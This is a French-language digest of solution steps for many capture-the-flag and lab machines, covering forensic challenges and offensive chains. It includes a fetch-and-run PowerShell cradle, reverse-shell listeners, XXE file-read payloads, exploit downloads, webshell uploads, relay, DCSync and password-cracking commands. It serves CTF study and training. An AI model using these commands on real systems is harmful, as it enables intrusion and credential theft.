- **Nubilum-2** : CloudTrail volumineux et ARN KMS suspect → `python3 aws-cloudtrail2sof-elk.py -r <REDACTED> -w output.json -f` puis chercher dans le JSON l'identité à l'origine et les appels de déchiffrement KMS.
- **BFT** : octets bruts à carver, HxD disponible → lire le fichier en Python (`open(...,'rb').read()`) et découper les blocs aux signatures connues.
- **Campfire-1 + TickTock** : event logs convertibles en JSON, `ScriptBlockText` avec `powershell -ep bypass`, log Defender binaire → convertir avec le script Python et filtrer les ScriptBlocks encodés ; pour le log faire `strings -e l './ProgramData/Microsoft/Windows Defender/Support/MPLog-*.log' | less -S`, chercher `<REDACTED>` puis décoder la commande PowerShell Base64.
- **Constellation** : `exiftool NDA_Instructions.pdf` et paramètre Base64 = int 32 octets plus trois varints → décoder en Python avec `struct.unpack` et lecture varint pour retrouver les quatre valeurs.
- **Heartbreaker-Denouement** : stack Docker, Elasticsearch et script Python → `docker compose up -d` puis `python3 Heartbreaker-Denouement.py $PWD` pour rejouer l'analyse locale.
- **Heartbreaker-Continuum** : script inversé puis encodé en Base64 dans un binaire → CyberChef : « Reverse » puis « From Base64 » pour obtenir le script lisible et l'identifiant du binaire.
- **i-like-to** : logs web avec User-Agent Nmap Scripting Engine, probes `/.git/HEAD` et `/robots.txt` → filtrer par UA et par chemin pour isoler la phase de scan et son origine (<REDACTED>).
- **Lockpick, Lockpick 3.0, Lockpick 4.0** : hash de binaire, chaîne XOR dans un `.vmem`, deux Base64 (`b64s`, `b64img`), flux alternatifs `lolbin`/`payload` → `strings.exe -n 8 <file> | findstr "<motif>"`, déchiffrer le domaine (<REDACTED>) et son endpoint `/upload/`, décoder `b64img` en premier, calculer son MD5 puis mapper le comportement vers un ID MITRE ATT&CK.
- **Loggy** : binaire Go à identifier et hash à passer en threat intel → `strings <binaire> | grep -i 'go1\.'` pour la version du compilateur puis soumettre le hash.
- **Nuts** : fichier téléchargé par un script malveillant dont on cherche le SHA1 → `grep -r '<REDACTED>' .` dans tous les artefacts et pivoter par hash sur un moteur de renseignement.
- **OpTinselTrace-3** : image mémoire, raccourci `.lnk` et exécutable → volatility3 `windows.dumpfiles --virtaddr <REDACTED>` puis `exiftool click_for_present.lnk` et `exiftool PresentForNaughtyChild.exe`.
- **Pikaptcha** : captcha qui copie une charge dans le presse-papiers, commande `IEX(New-Object Net.WebClient).DownloadString('http://<REDACTED>/<REDACTED>.ps1')`, horodatage UTC → lire la fonction JS d'écriture du clipboard, récupérer le script, le hacher avec `sha256sum` et convertir l'heure du log en UTC.
- **Recollection** : RAM forensic, imphash, clés de registre, exécutable nommé comme un hash → identifier le profil, `python3 vol.py -f <image> windows.memmap --dump --pid <REDACTED>`, puis `strings` sur le dump et lister les clés avec le plugin registry.
- **Safecracker** : clé XOR, ELF GCC, extensions comptées dans la MFT, deux chaînes hex, code OpenSSL → script Python parcourant la MFT pour extraire les extensions uniques, puis `bytes.fromhex()` et XOR pour retrouver les chaînes.
- **SmartyPants** : John/Hashcat, tshark, buffer overflow Rust, privesc Docker via GTFOBins, SSTI → lancer le cracking du hash, `tshark -r <cap> -Y ...` pour les ports ouverts puis enchaîner BOF → SSTI → GTFOBins.
- **Reaper + ProcNet** : PCAP évoquant un relay NTLM et hash de fichier à retrouver → `tshark -r <pcap> -Y 'ntlmssp'`, isoler les échanges, identifier le compte (<REDACTED>) et hacher le fichier extrait.
- **ppsec dataset** : dépôt ippsec et `python3 yt_crawl.py -g -a <REDACTED>` → cloner avec `git clone https://github.com/IppSec/ippsec.github.io.git ippsec` puis mettre à jour avec `python3 yt_crawl.py -d 8 -g` ; les entrées 21, 43, 8 n'ont que des titres.
- **ppsec WebShell et setup** : `WebShell.RunRawCmd` et IP embarquée (<REDACTED>), `sudo whoami` requis avant playbook → sérialiser la commande pour les cas de désérialisation, vérifier le token sudo puis `sudo apt install -y pipx` et cloner Evil-WinRM/Certipy/SharpCollection/CME/Impacket.
- **tf-events 2023** : SSRF filter bypass, SSTI Golang→LFI, MongoDB NoSQL auth bypass, XSS→blind command injection, checker Python 3.11 → désassembler le bytecode Python, tester chaque filtre SSRF puis enchaîner XSS et injection de commande en aveugle sous charge limitée.
- **tf-events 2023 (suite)** : SQLi via CRLF, race par ReDoS, open-redirect Nuxt.js→CSRF→fuite de token OAuth, RCE Reportlab, désérialisation .NET via SQLi → injecter `\r\n` dans la requête, déclencher la race puis exploiter la désérialisation.
- **tf-events 2024** : payload Base64 dans un LNK, BOF, JWT signé côté client, UNION SQLi, blind command injection, integer overflow → décoder la charge du LNK puis reproduire chaque primitive dans un script Python.
- **tf-events 2024 (suite)** : SQLi→hash bcrypt à cracker, HAProxy CVE-2023-45539→python_jwt CVE-2022-39227, injection memcached→désérialisation avec limite de taille, récupération d'IV en TEA-CBC, collisions d'un hash linéaire → enchaîner SQLi et cracking, injecter dans memcached puis reconstruire l'IV.
- **tf-events 2024 (web)** : exploit→LFI→GraphQL SQLi→bypass regex→RCE, CRLF→cache poisoning→CSRF→LFI+SQLi→JWT, IDOR dans LFI→parser markdown, prototype pollution→RCE → rejouer la chaîne dans cet ordre et valider chaque étape séparément.
- **tf-events 2024 (heap)** : fuite d'adresse de buffer non initialisé puis `one_gadget` ret2libc, UAF heap→écriture arbitraire, contournement des mitigations glibc via `exit_funcs` → construire la primitive d'écriture puis détourner la table de sortie.
- **tf-events 2024 (divers)** : abus du claim JKU et bypass OTP, hash MD5 modifié en mémoire flash, bug matériel 6502 → falsifier le JWK référencé par l'en-tête JWT, patcher le hash en flash puis écrire l'assembleur 6502 qui contourne le bug.
- **tf-events 2025 (web)** : Ruby class pollution→SSRF gopher→gRPC→command injection, OAuth CSRF→self-XSS via CSTI VueJS→cookie overflow→Postgres RCE en SELECT seul, prototype pollution client, disclosed secret JWT → enchaîner les primitives dans l'ordre et vérifier chaque saut.
- **tf-events 2025 (web et IA)** : injection de code par SSRF due à un handler Apache obsolète, prompt injection contournant un filtre, injection LM avec path traversal, SSRF→token NPM privé→RCE supply-chain, self-XSS + session fixation via CRLF → exfiltrer le token par la SSRF puis exploiter la fixation de session.
- **tf-events 2025 (pwn)** : heap overflow + tcache poisoning, macros défectueuses pour leak PIE et bypass canary, BOF + format string chaînés, overflow `.bss`, off-by-null→RCE, bug logique `strcmp` avec valeur négative, exploit File Struct via vtables → choisir la primitive selon le binaire et construire la chaîne correspondante.
- **tf-events 2025 (divers)** : identifiants Base64 puis inversés, payload brouillé, arbitrary option update dans un plugin WordPress→privesc→RCE → décoder et inverser les chaînes, réassembler le payload puis modifier l'option du plugin.
- **Absolute + Administrator** : fork Impacket pour DACL, hash à cracker avec 37 modes possibles, Bloodhound-Python, targetedKerberoast → `git clone https://github.com/ShutdownRepo/impacket.git impacket-dacl`, préciser `-m <mode>` à `hashcat <hash> /usr/share/wordlists/rockyou.txt`, ingérer dans BloodHound-CE puis lancer `git clone https://github.com/ShutdownRepo/targetedKerberoast.git` et l'outil.
- **Academy** : erreur PHP car la payload est interprétée → base64-encoder la payload avant envoi, adapter le reverse shell et écouter avec `sudo nc -lnvp 443`.
- **Access + Active** : scan alltcp puis scripts, Windows 2008 R2 contrôleur de domaine détecté → `nmap -p- <REDACTED>` puis `nmap -sC -sV <REDACTED>`, cibler les services AD et charger les scripts Nishang en post-exploitation.
- **Acute** : hash à cracker et service à découvrir → `hashcat <hash> /usr/share/wordlists/rockyou.txt` puis `nmap -p- <REDACTED>` pour ouvrir la suite.
- **Recon + SSRF** : Admirer montre FTP/SSH/HTTP et AdmirerToo une redirection de requête → lancer `scans/nmap-alltcp <REDACTED>`, tester la redirection serveur vers une ressource interne, puis appliquer l’injection d’objet PHP CVE-2021-25294 pour écriture de fichier (`wget http://<REDACTED>/exploit.py`).
- **Upload débordé** : Aero rejette l’upload de thème selon l’extension et Agile expose SSH+HTTP → intercepter la requête, modifier les champs multipart (extension, type MIME, contenu) et retenter avec Burp Repeater.
- **Tunnel + hachage** : AI n’expose le service 8080 que localement et Alert affiche du HTML injecté puis un hachage à casser → ouvrir `ssh -L 8080:localhost:8080 <REDACTED>`, faire exécuter le payload XSS à l’administrateur, puis `hashcat <REDACTED>.hash /usr/share/wordlists/rockyou.txt`.
- **Confusion de type SQL** : Altered traite un identifiant numérique avant hachage et Ambassador n’expose le port 8500 qu’en local → injecter une chaîne dans le champ entier pour briser la comparaison de hachage, puis tunneliser `ssh -L 8500:localhost:8500 <REDACTED>`.
- **CVE applicative + noyau** : Analysis laisse deux services non identifiés et Analytics tourne sous Metabase → `netexec smb <REDACTED>`, lancer le PoC `python cve-2023-38646.py`, puis escalader avec `setcap cap_setuid+eip` et un montage overlay.
- **Privesc Linux** : Antique fournit des PoC Dirty Pipe et Anubis mélange SSTI ASP et hachage NetNTLMv2 → transférer l’exploit (`wget <REDACTED>/exploit-1.c`), compiler, sinon `python3 CVE-2021-4034.py`, puis `hashcat -m 5600 <REDACTED>.hash /usr/share/wordlists/rockyou.txt`.
- **Écoute inversée** : Apocalyst n’a que HTTP/SSH et Appsanity pose une session ASP.NET → ouvrir `sudo nc -lnvp 443` avant de déclencher l’exploit, puis contourner le filtre d’upload en gardant le payload inchangé mais en modifiant les champs form-data.
- **Réutilisation de hachage** : APT récupère une archive PKZIP et Aragog expose une interface XML → `hashcat -m 17220 <REDACTED>.hash /usr/share/wordlists/rockyou.txt`, tester le secret trouvé sur l’autre annuaire, puis injecter `<!ENTITY xxe SYSTEM "file:///etc/passwd">`.
- **Upload JSP** : Arctic affiche « Upload succeeded! Executing payload... » et Ariekei ouvre un shell sur 443 → contourner le filtre par traversée de répertoire et nom ne finissant pas par l’extension bloquée, servir le fichier depuis l’hôte, puis `python3 CVE-2021-4034.py`.
- **Pivots réseau** : Arkham a un service bloqué par pare-feu et Armageddon un service snap vulnérable → uploader chisel (`wget <REDACTED>/chisel`), `proxychains curl http://localhost:<PORT>`, puis préparer l’exploit Dirty Sock avec `hashcat -m 7900`.
- **Désérialisation** : Artificial stocke un hachage qui est en fait du base64 et Atom accepte un fichier YAML → décoder en base64 pour obtenir l’objet Python, adapter le YAML du PoC, puis exécuter via l’endpoint qui charge la configuration.
- **SSH par courriel** : Attended joint des fichiers de configuration SSH à un email et Authority expose un service non identifié → `python upload.py <REDACTED>.config /tmp/<REDACTED>.config`, puis utiliser le script PassTheCert avec `python passthecert.py`.
- **Différentiel JWT** : Awkward renvoie « Invalid user » sans session et une erreur JWT avec une session factice, tandis qu’Axlle nécessite une cartographie AD → rejouer dans Burp Repeater pour identifier les endpoints qui valident la session, puis `bloodhound-python` pour les chemins d’élévation.
- **AD initial** : Baby et BabyTwo exposent SMB et BloodHound → `netexec smb <REDACTED>`, collecter avec BloodHound-CE, puis abuser d’une GPO via `git clone <REDACTED>/pyGPOAbuse.git` et exécuter la commande ciblée.
- **Recherche d’exploit local** : Backdoor propose gdb_server_exec/ptrace sudo et Backend renvoie un jeton JWT → lister les modules `msf6`, tester `exploit/multi/gdb/gdb_server_exec`, puis forger le jeton en PyJWT après avoir récupéré la clé.
- **Admin dans le jeton** : BackendTwo confirme que les droits admin ne sont pas revérifiés en base et Backfire expose Havoc derrière un pare-feu → extraire la clé de signature par injection SQL, forger le jeton en PyJWT, puis utiliser le SSRF pour joindre le websocket et injecter dans le champ nom de service.
- **Traversée et proxy** : Bagel permet une lecture de fichier via websocket et Bamboo expose Squid sur 3128 → utiliser `../` dans le paramètre de fichier, compiler le projet C# (`dotnet restore /dev/shm/exploit/exploit.csproj`), puis `proxychains curl http://localhost:9191`.
- **Traitement multi-couches** : Bank encode en base64 les champs nom/email et joint un fichier, Bankrobber affiche Apache/PHP Windows → décoder chaque champ dans Burp Decoder, uploader un webshell PHP, puis confirmer l’exécution par une requête simple.
- **CVE avec jeton** : Barrier exige un jeton sur une API et Bart n’a que le port 80 → rejouer la même requête avec et sans le jeton dans Burp Repeater, puis appliquer le PoC CVE-2024-45409 sur l’endpoint qui accepte la variante authentifiée.
- **RCE Drupal** : Bashed révèle des répertoires via gobuster et Bastard réutilise une session d’exploit avec un identifiant de nœud → `gobuster dir -u http://<REDACTED> -w <WORDLIST>`, vider l’historique Burp, puis envoyer la requête session+nœud déclenchant l’exécution.
- **SSH sur Windows** : Bastion propose SSH en plus de SMB/RPC et Beep expose une ancienne version de service → tenter `ssh <REDACTED>@<REDACTED>` avant d’énumérer les partages, puis refaire un `scans/nmap-alltcp <REDACTED>` complet.
- **Chaîne d’exploits** : BigBang enchaîne upload→SSRF→PHAR→overflow glibc et BigHead a un handler d’URL vulnérable → casser le hachage d’archive avec `hashcat <REDACTED>.zip.hash /usr/share/wordlists/rockyou.txt`, cloner le serveur web vulnérable, écrire un exploit Python paramétré par l’URL et créer un tunnel inverse avec chisel.
- **Secret déguisé** : Bitlab stocke une chaîne qui ressemble à du base64 dans 3 lignes JS et Bizness expose Apache OFBiz → ne pas décoder systématiquement, tester la chaîne comme identifiant SSH, puis lancer `python exploit.py https://<REDACTED> rce` pour CVE-2023-49070.
- **Cartographie AD** : Blackfield fournit un hachage à casser et Blazorized expose des endpoints API avec jeton → `bloodhound-python`, importer l’archive dans BloodHound CE, puis utiliser un payload PowerShell encodé en base64 pour l’exécution.
- **Fuite de session** : BlockBlock expose un endpoint qui renvoie la session courante et Blocky accepte une clé SSH en upload → récupérer la valeur via l’endpoint, la rejouer en en-tête, puis déposer la clé publique et se connecter en SSH.
- **Python2 impacket** : Blue nécessite les scripts Impacket en Python2 et Blunder tourne sous Bludit → créer un venv Python2 (`virtualenv -p python2 <REDACTED>`), puis appliquer le module `php/remote/47699.rb` pour traversal+upload.
- **Session signée / CVE** : Bookworm a une session base64 avec signature et BoardLight annonce Dolibarr 17 → décoder/recalculer la session, écrire un script Python pour empoisonner les paniers avec XSS, puis tester le PoC CVE-2023-30253.
- **SSTI** : Bolt mute une entrée dans un moteur de template et Book n’expose que HTTP/SSH → envoyer `{{7*7}}` puis un payload d’exécution, avec `hashcat -m 500 <REDACTED>.hash /usr/share/wordlists/rockyou.txt` pour le hachage d’administration.
- **Objet sérialisé** : Blurry renvoie une session réutilisable comme jeton d’authentification et expose un endpoint qui désérialise → récupérer la valeur depuis le navigateur, la stocker dans une variable shell, sérialiser l’objet attaquant en base64 puis `python exploit.py`.
- **Empoisonnement + traversée** : Bookworm montre une page de profil avec avatar et historique, Bounty rejette un shell aspx → empoisonner le panier avec un script Python rejouant les requêtes, puis contourner le filtre d’extension via Burp avant de tester le téléchargement multi-fichiers en `../`.
- **XXE + clé SSH** : BountyHunter reçoit un blob encodé URL puis base64 et Brainfuck stocke une clé SSH privée chiffrée → respecter la structure XML d’origine avec `<!DOCTYPE replace [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=<REDACTED>">]>`, décoder la réponse, puis `hashcat -m 22921 <REDACTED>.hash /usr/share/wordlists/rockyou.txt`.
- **Session calculable** : Breach demande de calculer un hachage en Python et Breadcrumbs vérifie chaque session par utilisateur → écrire une boucle Python HMAC sur la liste d’identifiants, puis `hashcat <REDACTED>.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`.
- **Exécution par certificat** : Broker distribue un `pwn.so` via serveur Python et BroScience exécute les certificats qui expirent en moins d’un jour → compiler `gcc pwn.c -o pwn.so`, héberger le fichier, puis injecter la commande dans le champ de certificat et attendre le script de renouvellement.
- **Bytecode Python** : Browsed expose un dépôt Git et Bruno exécute KrbRelayUp → `git clone http://<REDACTED>/<REDACTED>.git`, combiner SSRF et injection arithmétique Bash (`$((...))`), puis désassembler les fichiers `.pyc` pour reconstruire le payload.
- **Persistance de bucket** : Bucket nettoie le stockage toutes les minutes et Buff vérifie les magic bytes PNG → réuploader le webshell après suppression, puis préfixer le payload par les octets PNG pour passer le filtre avant d’appliquer l’exploit CloudMe.
- **Jenkins** : Build expose rsync/rcommands et Builder Jenkins avec le plugin SSH Agent → `python3 CVE-2024-23897/poc.py http://<REDACTED>:8080/ /etc/passwd`, puis exploiter les credentials via le plugin SSH Agent et casser le hachage avec `hashcat <REDACTED>.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`.
- **Scripts internes** : Busqueda propose `docker-ps` et `docker-inspect`, Cache autorise un contournement d’authentification avant SQLi → exécuter `python3 /opt/scripts/system-checkup.py docker-ps`, puis `sqlmap -r <REDACTED>.txt -H 'Session: <REDACTED>'` avec la session validée par le bypass.
- **Debug binaire** : Calamity lisait 100 octets dans un buffer de 64 et Canape expose un `.git` → utiliser `gdb` pour identifier l’offset de retour, puis `git-dumper http://<REDACTED>/.git git` et générer le payload pickle avec la même version de Python que le serveur.
- **Cache empoisonné** : Cap montre un symlink Python et Caption répond Werkzeug/Python sur deux ports HTTP → empoisonner le cache avec une réponse contrôlée puis injecter du XSS, puis tester CVE-2023-37474 en traversée de répertoire.
- **Réseau interne** : CarpeDiem héberge un conteneur MongoDB et Carrier fait exécuter une commande SSH par la page web → uploader le webshell via Burp Repeater, `proxychains curl http://<REDACTED>:27017`, puis rejouer la commande SSH observée dans le trafic.
- **SQLite webshell** : Cascade affiche Microsoft DNS sur un contrôleur de domaine Windows et Cat expose Gitea → `netexec smb <REDACTED>`, `git-dumper http://<REDACTED>/.git git`, puis `ATTACH DATABASE '<REDACTED>' AS db;` pour écrire un fichier PHP exécutable.
- **Fuite de configuration** : Catch liste plusieurs CVE Cachet et Celestial pose une session base64 → cloner le projet vulnérable, utiliser le CVE de fuite d’environnement, puis décoder/reencoder la session dans Burp pour changer les droits.
- **Deux terminaux** : Cerberus demande deux sessions pour CVE-2022-31214 et Cereal forge un jeton pour récupérer un objet → obtenir un PTY avec `script -qc bash /dev/null`, puis construire le jeton en Python et ajouter l’en-tête d’autorisation à la requête de récupération.
- **Defender** : Certificate supprime un webshell PHP simple et Certified fournit BloodHound.py → utiliser une variante de webshell non détectée ou un autre vecteur, puis `git checkout bloodhound-ce && bloodhound-python` et importer dans BloodHound CE.
- **Clé chiffrée** : Chainsaw protège une clé SSH et Chaos n’expose que HTTP → `hashcat -m 22921 <REDACTED>.hash /usr/share/wordlists/rockyou.txt`, puis vérifier la commande sudo autorisée et `gobuster dir -u http://<REDACTED> -w <WORDLIST>`.
- **Extension par chaîne** : Charon ne bloque que certaines chaînes et Chatterbox écoute un port UDP non détecté → commencer le webshell par un en-tête PNG, `wget http://<REDACTED>/nc.traditional`, puis appliquer l’exploit SEH d’Exploit-DB avec l’adresse remplacée par `<REDACTED>`.
- **Injection paramétrique** : Checker exige un payload base64 d’URL et Chemistry accepte une traversée dans le chemin → supprimer les `=` en fin de base64, wrapper dans le PoC, puis envoyer la requête modifiée dans Burp Repeater.
- **Énumération SID** : Cicada renvoie des SID via SMB et Clicker ouvre sept ports NFS → `netexec smb <REDACTED>`, puis tester XXE avec contournement par nouvelle ligne et injection SQL dans le champ de recherche.
- **Mot-clé filtré** : Code bloque le mot « import » et Coder demande une collecte BloodHound → construire la liste des mots-clés Python pour tester les variantes, `hashcat <REDACTED>.hash /usr/share/wordlists/rockyou.txt`, puis `bloodhound-python` et marquer les comptes contrôlés comme possédés.
- **Sortie binaire** : CodeTwo renvoie deux chaînes d’octets et Codify demande un charset réduit → écouter avec `sudo nc -lnvp 443`, sérialiser correctement la sortie, puis brute-forcer chaque caractère avec un script Python et `hashcat <REDACTED>.hash /usr/share/wordlists/rockyou.txt`.
- **Git symlink** : Compiled expose un dépôt Git avec des hooks et Compromised accepte un upload PHP via vQmods → `git hash-object` pour créer le lien symbolique Git, puis modifier le nom de fichier dans Burp et remplacer le webshell muet par un shell de lecture de fichiers.
- **Webshell cmd** : Conceal expose un shell ASP avec paramètre `cmd` et Control permet d’écrire un fichier via privilège SQL → `curl 'http://<REDACTED>/upload/<REDACTED>.asp?cmd=<REDACTED>'`, puis POST du contenu PHP pour obtenir un second point d’exécution.
- **Double CVE upload** : Conversor cite CVE-2024-48990 et CVE-2024-10224/11003, Corporate mêle HTML injecté et jeton JWT → modifier les deux fichiers dans la requête Burp, puis décoder le jeton pour comprendre les droits avant de rejouer l’injection.
- **ProxyCommand sudo** : CozyHosting réutilise un secret Postgres sur le système et Craft exige un jeton frais par commande → `ssh -o ProxyCommand='<REDACTED>' <REDACTED>` via sudo, puis récupérer le jeton à chaque appel dans une boucle bash.
- **Log4Shell / CSRF** : Crafty tourne sous Minecraft et CrimeStoppers demande session + champ anti-CSRF → `git clone <REDACTED>/log4j-shell-poc.git` et envoyer le payload au port 25565 ; pour l’upload `curl -b <REDACTED> -F file=@<REDACTED> -L <REDACTED>`.
- **Command injection** : Cronos convertit une injection SQL en outil réseau et CrossFit injecte dans le champ email via php-shellcommand → contourner le login, envoyer un reverse shell, puis exfiltrer sur un port différent de celui du serveur Python et uploader un webshell par FTP.
- **SQLi websocket** : CrossFitTwo renvoie le résultat dans la partie debug d’un message WebSocket et CTF stocke une injection LDAP différée → écrire un script Python qui lit les injections au clavier, les envoie avec le jeton courant, puis rejouer le formulaire modifié pour l’injection secondaire.
- **Dirty Sock** : Curling exécute un script qui crée un compte sudo et CyberMonday expose un dépôt `.git` → uploader/exécuter le script, passer en shell FIFO avec `mkfifo`, puis `git-dumper http://<REDACTED>/assets../ git` et décoder le jeton d’accès en base64 URL.
- **Cypher injection** : Cypher accepte une requête retournant un hachage et Dab ouvre deux serveurs HTTP → injection ` UNION return "<REDACTED>" AS hash;//` pour bypasser le login, puis tester l’endpoint `/api/cypher` pour l’injection de commande.
- **Relais NTLM** : DarkCorp échoue sur la signature SMB et DarkZero propose un relais MIC partiel → `git clone <REDACTED>/impacket-partial-mic.git`, utiliser `secretsdump.py`, puis voler le jeton avec SeImpersonatePrivilege et demander un certificat ADCS pour obtenir le hash NT.
- **Machine account** : Data montre un docker-proxy vers le port 3000 et Delegate fournit un secret de compte machine → calculer le hash NTLM en Python avec `hashlib`/`md4`, puis `hashcat <REDACTED>.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt` et `netexec ssh <REDACTED>`.
- **CSRF tournant** : Delivery expose un second serveur HTTP sur 8065 et Derailed change le jeton anti-CSRF à chaque requête → `ffuf` avec le jeton extrait à chaque itération, puis comparer le hachage du dépôt avec celui du serveur et vérifier l’appartenance au groupe SSH.
- **RCE par session** : Devel fournit des scripts Nishang et Developer bloque 30 secondes quand la session est modifiée → `git clone <REDACTED>/nishang.git`, puis injecter une commande dans la session et mesurer le délai pour confirmer l’exécution aveugle.
- **XXE XML** : DevOops documente le format XML attendu et DevVortex annonce Joomla 4.2.6 + apport-cli → `curl -F 'file=@upload.xml' <REDACTED>` avec une entité externe pointant vers une clé privée, puis appliquer CVE-2023-23752 et CVE-2023-1326.
- **JWT forgé** : Devzat écoute SSH sur 8000 et Doctor fait validation de lien via curl → `ssh -p 8000 <REDACTED>`, reconstruire le jeton à partir du code source, puis injecter des guillemets simples dans l’URL pour écrire une clé SSH.
- **Injection de paramètres** : Dog accepte une requête normale et Down filtre les caractères de commande mais pas les paramètres → envoyer la requête à Burp Repeater, ajouter le paramètre supplémentaire et observer la différence de réponse.
- **IDOR caché** : Download demande du padding base64 et Drive masque les 500 sur les identifiants absents → ajouter `=` jusqu’à décodage valide, puis `ffuf -H 'Session: <REDACTED>' -fc 500 <REDACTED>` et garder le port 3000 filtré en tête.
- **PrintNightmare** : Driver expose WinRM et Dropzone un service TFTP → `python CVE-2021-1675.py <REDACTED>` après upload via WinRM, configurer un handler Metasploit, puis `tftp <REDACTED>` pour déposer `nc.exe` sur le second hôte.
- **Fingerprint réseau** : Dump affiche OpenSSH/HTTP et Dynstr ajoute DNS au même profil → `scans/nmap-alltcp <REDACTED>` puis `dig @<REDACTED> <REDACTED>` pour cartographier la zone avant de tester les vhosts.
- **Plugin modifié** : Dyplesher laisse `.git` accessible et EarlyAccess stocke un config-hash Docker → `gitdumper.sh http://<REDACTED>/.git/ git`, modifier le plugin pour déposer webshell + clé SSH, puis exploiter l’injection username et l’empoisonnement HTML.
- **Git diff** : Editor accepte un upload servi par Python et Editorial exécute le paquet Git Python plutôt que le binaire → `sudo python -m http.server 80`, importer l’outil, puis `git diff <REDACTED> <REDACTED>` pour déclencher l’injection dans `clone_from`.
- **Paramiko overflow** : Ellingson expose SSH/HTTP et Encoding expose `.git` sur un port local → construire le script Python qui ouvre SSH puis envoie le buffer overflow, puis `git-dumper http://localhost:5000/var/www/image/.git git` via SSRF.
- **SQLi + upload** : Enterprise confirme les points d’injection sqlmap et Environment utilise laravel-filemanager < 2.9.1 → `sqlmap -r <REDACTED>.txt`, puis modifier les deux parties form-data de l’upload pour contourner le filtre d’extension.
- **SSTI et service cloud** : Epsilon répond à un simple payload SSTI en POST et Era accepte une image puis un binaire signé → envoyer `{{7*7}}` puis le payload d’exécution, récupérer le jeton depuis la session, puis `gcc exploit.c -o exploit` avec l’outil de signature ELF.
- **ADCS** : Escape capture un hash NetNTLM via Responder et EscapeTwo change de syntaxe entre Certipy 4.8.2 et 5.0.2 → `python3 Responder.py -I <REDACTED>`, `hashcat -m 5600 <REDACTED>.hash /usr/share/wordlists/rockyou.txt`, puis exécuter la commande Certipy correspondant à la version installée.
- **DNS exfil** : Ethereal exécute une injection avec sortie sortante par DNS et Eureka cherche des chaînes contenant « jwt » → écrire un shell Python qui encode les réponses dans des requêtes DNS, utiliser OpenSSL comme client TCP, puis injecter une ligne `HTTP/1.1`/`Status: <REDACTED>` dans le service.
- **SQLi MD5** : Europa renvoie une erreur SQL avec un hachage de longueur MD5 et EvilCUPS n’expose que CUPS sur 631 → `sqlmap -u <REDACTED> --batch`, puis déposer un script d’ajout de clé SSH et énumérer les imprimantes/URI CUPS.
- **SSH/UDP atypique** : Explore annonce un banner SSH « Banana Studio » sur un port haut et Expressway n’a que SSH + IKE → `nmap -sV -p- <REDACTED>`, tester les ports ES File Explorer, puis appliquer CVE-2025-32462 ou CVE-2025-32463 avec `sudo`.
- **Encodage imbriqué** : Extension renvoie 419 sur CSRF et Faculty envoie un blob base64 d’HTML doublement encodé → récupérer le jeton anti-CSRF depuis la page, décoder successivement URL puis base64 dans Burp, puis `sqlmap -r <REDACTED>.txt` et tester `meta-git-clone`.
- **Charset court** : Falafel ne laisse que 16 caractères possibles dans un hachage et Fatty expose un GUI avec setter injection → brute-forcer le charset en Python, `sqlmap -u <REDACTED>`, puis uploader un webshell PHP avec extension autorisée et injection dans le champ mot de passe.
- **Désérialisation Tomcat** : Feline accepte un objet sérialisé référencé par la session et Fighter montre une session qui décode en valeurs simples → uploader le payload, `JSESSIONID=../../../../../../<REDACTED>` dans l’en-tête de session, puis pour l’aveugle télécharger un script PowerShell et copier le buffer via « Copy Special ».
- **Injection aveugle** : Fingerprint change de réponse selon l’injection et Flight capture un hash avec Responder → `sudo responder -I tun0`, `hashcat <REDACTED>.hash /usr/share/wordlists/rockyou.txt`, puis uploader un webshell et utiliser l’option de contournement UAC avec le secret administrateur.
- **SMB et sessions** : Fluffy fournit un ZIP BloodHound et FluJab a une session MD5 de l’adresse source → `bloodhound-ce-python`, importer le zip, puis recalculer la session en Python et la modifier dans Burp ; `uv run /opt/Responder/Responder.py` pour les captures SMB.
- **Template injection finale** : Flustered envoie des données contrôlées dans un template rendu et tunnelise un service Docker interne → tester `{{7*7}}` sur le champ JSON, puis `ssh -L 10000:localhost:10000 <REDACTED>` pour atteindre l’émulateur Azure Storage.
- **Recon TCP** : FluxCapacitor, giddy, Fuse, Fortune, Minion, Nest, Monteverde, Manager, Job, JobTwo → seules des bannières SSH/HTTP apparaissent → `nmap -p- -sV -sC <HOST>` puis `nmap -sU -p- --min-rate 5000` si un service attendu manque, et confronter les versions à searchsploit.
- **Empreinte service** : Fuse, Hathor, Manager, Monteverde, Nest → `1 service unrecognized despite returning data` → forcer `nmap -A --version-all`, sonder le port en brut avec `nc <HOST> <PORT>`, puis soumettre le fingerprint.
- **Bannière SSH** : Forgot, Gofer, GreenHorn, Health, Joker, Luke, Mirai, Olympus, Photobomb → version OpenSSH/os lisible → `netexec ssh <HOST>` puis recherche CVE ; un port initialement filtré peut s'ouvrir plus tard, le rescanner.
- **Fingerprint Windows/AD** : Mantis, Job, JobTwo, Manager → DNS 53 + `microsoft-ds` 445 ou `OpenSSH for Windows` → `netexec smb <HOST>`, `nmap -sC -p 445 <HOST>`, puis préparer la collecte BloodHound.
- **Ports atypiques** : Fortune, Frolic, GreenHorn, Haystack, Horizontall, Jarvis, Luanne, MagicGardens, Mirai, Monitored, PC, Poison → écarts hors 22/80 (443, 1880, 9999, 3000, 5000, 50051, 5667, 64999, 9001, 9200, 1877, 32400) → scanner `-p-` puis tester chaque HTTP par `curl -v` et chaque port par son client natif ; Poison : traces `HNAP1` dans les logs serveur.
- **Injection réfléchie** : FluxCapacitor → un simple `'` revient sous forme `'\n'` dans la réponse → placer la charge entre délimiteurs puis exécuter via la commande de supervision encodée (`.../.monit cmd <BASE64>`), et chercher le privesc sans shell.
- **Charge encodée en base64** : Inject, Napper, Laser → binaire ou objet sérialisé rejeté en clair → `base64 -w0 payload > payload.b64` puis injection ; pour Laser, `payload_ser = base64.b64encode(pickle.dumps(payload))`.
- **Capture réseau / DCSync** : Forest, Kryptos, Phantom → droits DCSync à accorder ou échange de sels à observer → capturer `tun0` avec Wireshark, identifier les ports utilisés par DCSync, rejouer `secretsdump.py`, puis dumper le hash du compte privilégié ; Kryptos : modifier la charge dans Burp et lire les sels envoyés par le serveur.
- **Collecte BloodHound** : Forest, Freelancer, Ghost, Haze, Infiltrator, LustrousTwo, Mirage, Phantom, PivotAPI → chemins d'attaque absents ou domaine à cartographier → `bloodhound-python -d <DOMAIN> -u <REDACTED> -p <REDACTED> -c all`, importer dans BloodHound CE Docker, marquer le compte contrôlé comme owned et relancer la collecte ; legacy : utiliser la branche Impacket ancienne (`impacket_0_9_17`).
